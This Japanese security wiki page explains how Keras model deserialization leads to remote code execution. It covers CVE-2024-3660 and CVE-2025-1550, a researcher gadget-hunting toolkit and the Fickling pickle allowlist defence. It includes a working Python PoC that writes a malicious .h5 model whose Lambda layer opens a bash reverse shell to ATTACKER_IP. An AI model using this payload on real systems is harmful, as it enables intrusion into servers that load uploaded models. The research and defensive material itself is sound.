# <span class="translation-source-anchor" id="keras-model-deserialization-rce-and-gadget-hunting"></span>KerasモデルのデシリアライズによるRCEとガジェット探索

{{#include ../banners/hacktricks-training.md}}

このページでは、Kerasモデルのデシリアライズパイプラインに対する実践的なエクスプロイト手法を概説し、ネイティブの.keras形式の内部構造と攻撃対象領域を説明するとともに、Model File Vulnerability（MFV）や修正後に利用可能なガジェットを見つけるための研究者向けツールキットを紹介します。

## <span class="translation-source-anchor" id="keras-model-format-internals"></span>.kerasモデル形式の内部構造

.kerasファイルは、少なくとも次の内容を含むZIPアーカイブです。<sup>[[1]](#references)</sup>
- metadata.json – 一般情報（例：Kerasのバージョン）
- config.json – モデルのアーキテクチャ（主な攻撃対象領域）
- model.weights.h5 – HDF5形式の重み

config.jsonによって再帰的なデシリアライズが行われます。Kerasはモジュールをインポートし、クラスや関数を解決して、攻撃者が制御する辞書からレイヤーやオブジェクトを再構築します。<sup>[[1]](#references)</sup>

Denseレイヤーオブジェクトの例：

```json
{
  "module": "keras.layers",
  "class_name": "Dense",
  "config": {
    "units": 64,
    "activation": {
      "module": "keras.activations",
      "class_name": "relu"
    },
    "kernel_initializer": {
      "module": "keras.initializers",
      "class_name": "GlorotUniform"
    }
  }
}
```

デシリアライズでは、次の処理が行われます。<sup>[[1]](#references)</sup>
- module/class_nameキーに基づくモジュールのインポートとシンボルの解決
- 攻撃者が制御するkwargsを使ったfrom_config(...)の呼び出し、またはコンストラクターの呼び出し
- ネストされたオブジェクト（活性化関数、初期化子、制約など）の再帰的な処理

従来、config.jsonを作成する攻撃者には、次の3つの操作が可能でした。<sup>[[1]](#references)</sup>
- インポートするモジュールの制御
- 解決するクラスや関数の制御
- コンストラクターやfrom_configに渡すkwargsの制御

## <span class="translation-source-anchor" id="cve-2024-3660--lambda-layer-bytecode-rce"></span>CVE-2024-3660 – LambdaレイヤーのバイトコードによるRCE

根本原因：
- 従来のLambdaデシリアライズでは、攻撃者が制御するマーシャリング済みコードからPython関数を再構築していました。`func_load()`はペイロードをBase64デコードし、`marshal.loads()`を呼び出して`FunctionType`を作成します。生成された関数のバイトコードはLambdaの呼び出し時に実行されます。また、影響を受ける2.13未満のローダーは、従来形式に対するセーフモードのチェックを実施していませんでした。<sup>[[3]](#references)[[16]](#references)[[17]](#references)[[18]](#references)</sup>

ネイティブのKeras v3アーカイブでは、Lambda関数は`__lambda__`オブジェクトとして表され、その`code`フィールドにBase64エンコードされたマーシャリング済みコードが格納されます。<sup>[[17]](#references)[[18]](#references)</sup>

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "exploit_lambda",
    "function": {
      "class_name": "__lambda__",
      "config": {
        "code": "<base64(marshal.dumps(function.__code__))>",
        "defaults": null,
        "closure": null
      }
    }
  }
}
```

Mitigation:
- Kerasは、ネイティブのKeras v3形式ではデフォルトで`safe_mode=True`を適用します。`Lambda`内のシリアライズされたPythonラムダは、ユーザーが`safe_mode=False`を明示的に指定しない限りブロックされます。ただし、この保護は従来形式には同じようには適用されません。<sup>[[1]](#references)[[16]](#references)[[17]](#references)</sup>

Notes:
- 従来形式（古いHDF5保存形式）や古いコードベースでは、最新のチェックが適用されない場合があるため、被害者が古いローダーを使っていれば、「ダウングレード」型の攻撃が依然として成立する可能性があります。

## <span class="translation-source-anchor" id="cve-2025-1550--arbitrary-module-import-in-keras-30038x"></span>CVE-2025-1550 – Keras 3.0.0～3.8.xにおける任意のモジュールインポート

根本原因：
- `_retrieve_class_or_fn`は、`config.json`に含まれる攻撃者が制御するモジュール文字列に対して`importlib.import_module(module)`を使用していました。
- 影響：細工された`.keras`アーカイブにより、`Model.load_model()`が攻撃者の選択したPythonモジュールや関数をインポートし、インポート時の副作用を発生させ、攻撃者が制御する引数を渡すことが可能でした。`safe_mode=True`の場合でも同様です。<sup>[[1]](#references)[[4]](#references)</sup>

エクスプロイトの概要：

```json
{
  "module": "maliciouspkg",
  "class_name": "Danger",
  "config": {"arg": "val"}
}
```

セキュリティの改善点（Keras ≥ 3.9）：<sup>[[1]](#references)[[2]](#references)</sup>
- モジュールの許可リスト：インポートを公式エコシステムのモジュール（keras、keras_hub、keras_cv、keras_nlp）に制限
- セーフモードの既定値：safe_mode=Trueにより、安全でないLambdaのシリアライズ済み関数の読み込みをブロック
- 基本的な型チェック：デシリアライズされたオブジェクトが想定された型と一致する必要がある

## <span class="translation-source-anchor" id="practical-exploitation-tensorflow-keras-hdf5-h5-lambda-rce"></span>実践的なエクスプロイト：TensorFlow-Keras HDF5（.h5）LambdaによるRCE

レガシーなTensorFlow-Kerasのデプロイ環境では、HDF5モデルファイル（`.h5`）が依然として受け入れられる場合があります。攻撃者がモデルをアップロードでき、サーバーが後でそれを読み込むか推論を実行する場合、脆弱なローダーは、攻撃者が制御するPythonコードを含むLambdaレイヤーをデシリアライズできます。そのコードは、アプリケーションのモデル処理ワークフロー内で実行される可能性があります。<sup>[[3]](#references)[[7]](#references)[[16]](#references)</sup>

ターゲットがモデルを呼び出したときにLambdaがリバースシェルを実行する、悪意のある.h5を作成する最小限のPoC：

```python
import tensorflow as tf

def exploit(x):
    import os
    os.system("bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'")
    return x

m = tf.keras.Sequential()
m.add(tf.keras.layers.Input(shape=(64,)))
m.add(tf.keras.layers.Lambda(exploit))
m.compile()
m.save("exploit.h5")  # legacy HDF5 container
```

注意点と信頼性を高めるヒント：
- トリガーとなる箇所は形式やワークフローによって異なります。参照先の記事では、予測時にペイロードが2回実行されることが確認されています。副作用は繰り返し発生するものとみなし、ペイロードは冪等にしてください。<sup>[[7]](#references)</sup>
- バージョンの固定：シリアライズの不整合を避けるため、対象のTF/Keras/Pythonのバージョンに合わせます。たとえば、対象がTensorFlow 2.13.1を使用している場合は、Python 3.8環境で成果物を構築します。<sup>[[7]](#references)</sup>
- 環境をすばやく再現する方法：

```dockerfile
FROM python:3.8-slim
RUN pip install tensorflow-cpu==2.13.1
```

- 検証：os.system("ping -c 1 YOUR_IP")のような無害なペイロードを使うと、リバースシェルに切り替える前に実行を確認できます（例：tcpdumpでICMPを観測する）。<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="post-fix-gadget-surface-inside-allowlist"></span>修正後も許可リスト内に残るガジェットの攻撃面

Kerasのモジュール許可リストとセーフモードを有効にしても、許可された呼び出し可能オブジェクトが副作用を引き起こす可能性があります。たとえば、`keras.utils.get_file`はURLからダウンロードし、設定されたキャッシュ場所に書き込むため、ガジェットの分析対象となり得ます。<sup>[[1]](#references)[[19]](#references)</sup>

Lambdaの設定候補（制御されたテストで呼び出しシグネチャを検証してください）：

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "dl",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/artifact.bin",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}
```

重要な制約：
- `Lambda.call()`は、モデル入力を常に最初の位置引数として渡し、設定された`arguments`をキーワード引数として渡します。`get_file`では、その位置引数の値が`fname`に設定されます。テンソルとパスの不一致により、ダウンロード前にこの候補が失敗する可能性があるため、確実に動作するガジェットではありません。<sup>[[1]](#references)[[16]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="ml-pickle-import-allowlisting-for-aiml-models-fickling"></span>AI/MLモデル向けのML pickleインポート許可リスト（Fickling）

多くのAI/MLモデル形式（PyTorchの`.pt`/`.pth`/`.ckpt`、joblib/scikit-learnの成果物、その他のPythonネイティブ形式）には、Pythonのpickleデータが埋め込まれています。前述のレガシーなKeras Lambdaの経路では、代わりにマーシャリングされた関数バイトコードが使用されるため、これは別個のデシリアライズリスクです。pickleのオペコードはデシリアライズ中に攻撃者が制御する動作を実行できます。モデルの改ざんやRCEなどが可能であり、単純なスキャナーでは未知のものやリストにない危険なインポートを見逃すおそれがあります。<sup>[[7]](#references)[[8]](#references)[[14]](#references)[[18]](#references)</sup>

実用的なフェイルクローズ型の防御策として、Pythonのpickleデシリアライザーにフックし、アンピックリング中にレビュー済みの無害なML関連インポートのみを許可できます。Trail of BitsのFicklingはこのポリシーを実装しており、公開されている数千件のHugging Face pickleをもとに作成された、厳選されたMLインポート許可リストを同梱しています。<sup>[[8]](#references)[[13]](#references)</sup>

「安全な」インポートのセキュリティモデル（研究と実践から導き出した指針）：pickleで使用されるインポート済みシンボルは、次の条件をすべて満たす必要があります。<sup>[[8]](#references)</sup>
- コードの実行や実行の誘発をしない（コンパイル済み／ソースコードオブジェクト、シェルコマンドの実行、フックなどを含まない）
- 任意の属性や項目の取得・設定を行わない
- pickle VMから他のPythonオブジェクトをインポートしたり、その参照を取得したりしない
- 間接的なものも含め、二次デシリアライザー（marshalやネストされたpickleなど）を起動しない

プロセスの起動時にできるだけ早くFicklingの保護機能を有効にし、フレームワークによるpickleの読み込み（torch.load、joblib.loadなど）もすべてチェックされるようにします。<sup>[[9]](#references)</sup>

```python
import fickling
# Sets global hooks on the stdlib pickle module
fickling.hook.activate_safe_ml_environment()
```

運用上のヒント：
- 必要に応じて、フックを一時的に無効化／再有効化できます。<sup>[[9]](#references)</sup>

```python
fickling.hook.deactivate_safe_ml_environment()
# ... load fully trusted files only ...
fickling.hook.activate_safe_ml_environment()
```

- 既知の安全なモデルがブロックされる場合は、シンボルをレビューしたうえで、使用環境の許可リストを拡張できます。<sup>[[9]](#references)</sup>

```python
fickling.hook.activate_safe_ml_environment(also_allow=[
    "package.subpackage.safe_symbol",
    "another.safe.import",
])
```

- Ficklingには、より細かく制御したい場合に使える汎用的な実行時ガードも用意されています。<sup>[[9]](#references)</sup>
  - fickling.always_check_safety()で、すべてのpickle.load()に対するチェックを強制
  - スコープを限定して強制する場合は、with fickling.check_safety():
  - 単発のチェックには、fickling.load(path) / fickling.is_likely_safe(path)

- 可能であれば、pickle以外のモデル形式（SafeTensorsなど）を優先してください。<sup>[[15]](#references)</sup>pickleを受け入れざるを得ない場合は、最小権限でネットワークへの送信を無効にした環境でローダーを実行し、許可リストを適用してください。

この許可リスト優先の戦略は、高い互換性を保ちながら、一般的なML pickleのエクスプロイト経路を効果的にブロックします。ToBのベンチマークでは、Ficklingは合成された悪意のあるファイルを100%検出し、主要なHugging Faceリポジトリの安全なファイルの約99%を許可しました。<sup>[[8]](#references)[[10]](#references)</sup>


## <span class="translation-source-anchor" id="researcher-toolkit"></span>研究者向けツールキット

1) 許可されたモジュールにおけるガジェットの体系的な発見

keras、keras_nlp、keras_cv、keras_hub 全体で候補となる呼び出し可能オブジェクトを列挙し、ファイル／ネットワーク／プロセス／環境への副作用があるものを優先します。<sup>[[1]](#references)</sup>

<details>
<summary>許可リストに登録された Keras モジュール内の、危険性が潜在する呼び出し可能オブジェクトを列挙する</summary>

```python
import importlib, inspect, pkgutil

ALLOWLIST = ["keras", "keras_nlp", "keras_cv", "keras_hub"]

seen = set()

def iter_modules(mod):
    if not hasattr(mod, "__path__"):
        return
    for m in pkgutil.walk_packages(mod.__path__, mod.__name__ + "."):
        yield m.name

candidates = []
for root in ALLOWLIST:
    try:
        r = importlib.import_module(root)
    except Exception:
        continue
    for name in iter_modules(r):
        if name in seen:
            continue
        seen.add(name)
        try:
            m = importlib.import_module(name)
        except Exception:
            continue
        for n, obj in inspect.getmembers(m):
            if inspect.isfunction(obj) or inspect.isclass(obj):
                sig = None
                try:
                    sig = str(inspect.signature(obj))
                except Exception:
                    pass
                doc = (inspect.getdoc(obj) or "").lower()
                text = f"{name}.{n} {sig} :: {doc}"
                # Heuristics: look for I/O or network-ish hints
                if any(x in doc for x in ["download", "file", "path", "open", "url", "http", "socket", "env", "process", "spawn", "exec"]):
                    candidates.append(text)

print("\n".join(sorted(candidates)[:200]))
```

</details>

2) 直接デシリアライズをテストする（.keras アーカイブは不要）

細工した辞書を Keras のデシリアライザーに直接渡し、受け入れられるパラメーターを調べ、副作用を観察します。<sup>[[1]](#references)</sup>

```python
import keras

cfg = {
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "probe",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/x",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}

layer = keras.saving.deserialize_keras_object(cfg, safe_mode=True)  # Observe behavior
```

3) バージョンや形式をまたいだ調査

Keras は複数のコードベース／世代に存在し、それぞれガードや形式が異なります。<sup>[[1]](#references)</sup>
- TensorFlow 組み込みの Keras：tensorflow/python/keras（レガシー、削除予定）
- tf-keras：別個にメンテナンス
- マルチバックエンド対応の公式 Keras 3：ネイティブの .keras を導入

コードベースや形式（.keras とレガシー HDF5）をまたいでテストを繰り返し、リグレッションやガードの欠如を見つけます。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Keras モデルのデシリアライズにおける脆弱性の調査（huntr ブログ）](https://blog.huntr.com/hunting-vulnerabilities-in-keras-model-deserialization)
- [2] [Keras PR #20751 – シリアライズにチェックを追加](https://github.com/keras-team/keras/pull/20751)
- [3] [CVE-2024-3660 – Keras Lambda のデシリアライズによる RCE](https://nvd.nist.gov/vuln/detail/CVE-2024-3660)
- [4] [CVE-2025-1550 – Keras における任意のモジュールのインポート（≤ 3.8）](https://nvd.nist.gov/vuln/detail/CVE-2025-1550)
- [5] [huntr レポート – 任意のインポート #1](https://huntr.com/bounties/135d5dcd-f05f-439f-8d8f-b21fdf171f3e)
- [6] [huntr レポート – 任意のインポート #2](https://huntr.com/bounties/6fcca09c-8c98-4bc5-b32c-e883ab3e4ae3)
- [7] [HTB Artificial – TensorFlow .h5 の Lambda による root 権限の RCE](https://0xdf.gitlab.io/2025/10/25/htb-artificial.html)
- [8] [Trail of Bits ブログ – Fickling の新しい AI/ML pickle ファイルスキャナー](https://blog.trailofbits.com/2025/09/16/ficklings-new-ai/ml-pickle-file-scanner/)
- [9] [Fickling – AI/ML 環境のセキュリティ保護（README）](https://github.com/trailofbits/fickling#securing-aiml-environments)
- [10] [Fickling pickle スキャンのベンチマークコーパス](https://github.com/trailofbits/fickling/tree/master/pickle_scanning_benchmark)
- [11] [Picklescan](https://github.com/mmaitre314/picklescan)
- [12] [ModelScan](https://github.com/protectai/modelscan)
- [13] [model-unpickler](https://github.com/goeckslab/model-unpickler)
- [14] [Sleepy Pickle 攻撃の背景情報](https://blog.trailofbits.com/2024/06/11/exploiting-ml-models-with-pickle-file-attacks-part-1/)
- [15] [SafeTensorsプロジェクト](https://github.com/safetensors/safetensors)
- [16] [CERT/CC VU#253266 – Keras 2 Lambdaレイヤーで任意のコードを注入可能](https://kb.cert.org/vuls/id/253266)
- [17] [Keras Lambdaレイヤーのソース（v3.10.0）](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/layers/core/lambda_layer.py)
- [18] [Keras Pythonユーティリティのソース（v3.10.0）](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/utils/python_utils.py)
- [19] [Keras `get_file` API](https://keras.io/api/utils/python_utils/#get_file-function)

{{#include ../banners/hacktricks-training.md}}
